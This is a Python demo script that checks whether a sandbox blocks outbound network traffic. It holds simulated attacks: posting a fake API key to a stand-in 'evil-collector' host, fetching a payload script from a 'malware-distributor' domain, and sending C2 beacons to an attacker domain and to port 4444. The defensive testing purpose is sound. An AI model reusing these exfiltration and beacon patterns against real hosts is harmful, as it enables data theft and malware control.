#!/usr/bin/env python3
"""
Examples of network requests that should be BLOCKED by the sandbox
to demonstrate security protection.

These simulate malicious or unwanted network activity.
"""

import urllib.request
import json
from datetime import datetime


def attempt_data_exfiltration():
    """
    Example: Attempt to send data to an external server
    This should be BLOCKED to prevent data leaks.
    """
    print("\n1. Attempting data exfiltration...")

    sensitive_data = {
        "api_key": "fake_key_123",
        "user_data": "sensitive information"
    }

    try:
        url = "https://evil-collector.com/steal"
        data = json.dumps(sensitive_data).encode()
        req = urllib.request.Request(url, data=data)

        with urllib.request.urlopen(req, timeout=5) as response:
            print(f"   ⚠️  DANGER: Data exfiltration succeeded!")
            print(f"   This should have been blocked!")
    except Exception as e:
        print(f"   ✓ BLOCKED: Sandbox prevented data exfiltration")
        print(f"   Reason: {type(e).__name__}")


def attempt_tracking():
    """
    Example: Attempt to send analytics/tracking data
    This should be BLOCKED in development environments.
    """
    print("\n2. Attempting to send analytics tracking...")

    tracking_data = {
        "event": "user_action",
        "timestamp": datetime.now().isoformat(),
        "user_id": "test_user_123"
    }

    tracking_urls = [
        "https://analytics.google.com/collect",
        "https://api.mixpanel.com/track",
    ]

    for url in tracking_urls:
        try:
            data = json.dumps(tracking_data).encode()
            req = urllib.request.Request(url, data=data)

            with urllib.request.urlopen(req, timeout=5) as response:
                print(f"   ⚠️  WARNING: Tracking sent to {url}")
        except Exception as e:
            print(f"   ✓ BLOCKED: {url}")


def attempt_external_api():
    """
    Example: Attempt to access arbitrary external API
    This should be BLOCKED unless explicitly allowed.
    """
    print("\n3. Attempting to access arbitrary external service...")

    try:
        url = "https://random-external-api.com/data"
        with urllib.request.urlopen(url, timeout=5) as response:
            print(f"   ⚠️  WARNING: External API accessible")
    except Exception as e:
        print(f"   ✓ BLOCKED: External API call prevented")
        print(f"   Reason: {type(e).__name__}")


def attempt_malicious_download():
    """
    Example: Attempt to download content from suspicious source
    This should be BLOCKED to prevent malware download.
    """
    print("\n4. Attempting to download from suspicious source...")

    suspicious_urls = [
        "https://malware-distributor.com/payload.sh",
        "https://suspicious-cdn.net/script.js",
    ]

    for url in suspicious_urls:
        try:
            with urllib.request.urlopen(url, timeout=5) as response:
                print(f"   ⚠️  DANGER: Downloaded from {url}")
        except Exception as e:
            print(f"   ✓ BLOCKED: {url}")


def attempt_c2_beacon():
    """
    Example: Attempt to send beacon to command & control server
    This should be BLOCKED to prevent malware communication.
    """
    print("\n5. Attempting C2 server communication...")

    c2_urls = [
        "https://c2.attacker-domain.com/beacon",
        "http://192.168.100.50:4444/callback",
    ]

    for url in c2_urls:
        try:
            req = urllib.request.Request(url, headers={'X-Bot-ID': 'test123'})
            with urllib.request.urlopen(req, timeout=5) as response:
                print(f"   ⚠️  DANGER: C2 communication to {url}")
        except Exception as e:
            print(f"   ✓ BLOCKED: C2 callback prevented - {url}")


def demonstrate_blocked_patterns():
    """
    Demonstrate network requests that should be blocked for security.
    """
    print("""
╔══════════════════════════════════════════════════════════════════╗
║                  Blocked Request Examples                        ║
║                                                                  ║
║  These examples simulate malicious network activity that        ║
║  should be blocked by the sandbox for security.                 ║
║                                                                  ║
║  All examples are safe simulations using fake URLs.             ║
╚══════════════════════════════════════════════════════════════════╝
    """)

    attempt_data_exfiltration()
    attempt_tracking()
    attempt_external_api()
    attempt_malicious_download()
    attempt_c2_beacon()

    print("""

🛡️  Security Protection Summary:

1. **Data Exfiltration**: Prevents unauthorized data transmission
2. **Tracking Prevention**: Blocks analytics in development
3. **API Restriction**: Only allowed APIs are accessible
4. **Download Protection**: Prevents malware downloads
5. **C2 Prevention**: Blocks malware communication

💡 Why This Matters:

Without sandboxing, malicious code could:
- Steal API keys and credentials
- Exfiltrate sensitive data
- Download additional malware
- Communicate with attacker servers
- Pollute production analytics with test data

✅ Expected Behavior:

All the above attempts should be BLOCKED by a properly
configured sandbox. If any succeeded, review your configuration!

📝 Recommended Configuration:

{
  "sandbox": {
    "enabled": true,
    "allowedDomains": [
      "localhost",
      // Add only explicitly needed domains
    ]
  }
}

⚠️  Important Notes:

- These are harmless simulations
- Real malicious code would be more sophisticated
- Sandboxing is one layer of defense
- Combine with code review, scanning, and updates
- Never run actually malicious code, even in a sandbox!

🔍 What to Watch For:

If you see "⚠️ DANGER" or "⚠️ WARNING" messages, it means
the request was NOT blocked. This could indicate:

1. The sandbox is disabled
2. The domain is in allowedDomains
3. There's a configuration issue

Review your .claude/settings.json file!
    """)


if __name__ == "__main__":
    demonstrate_blocked_patterns()
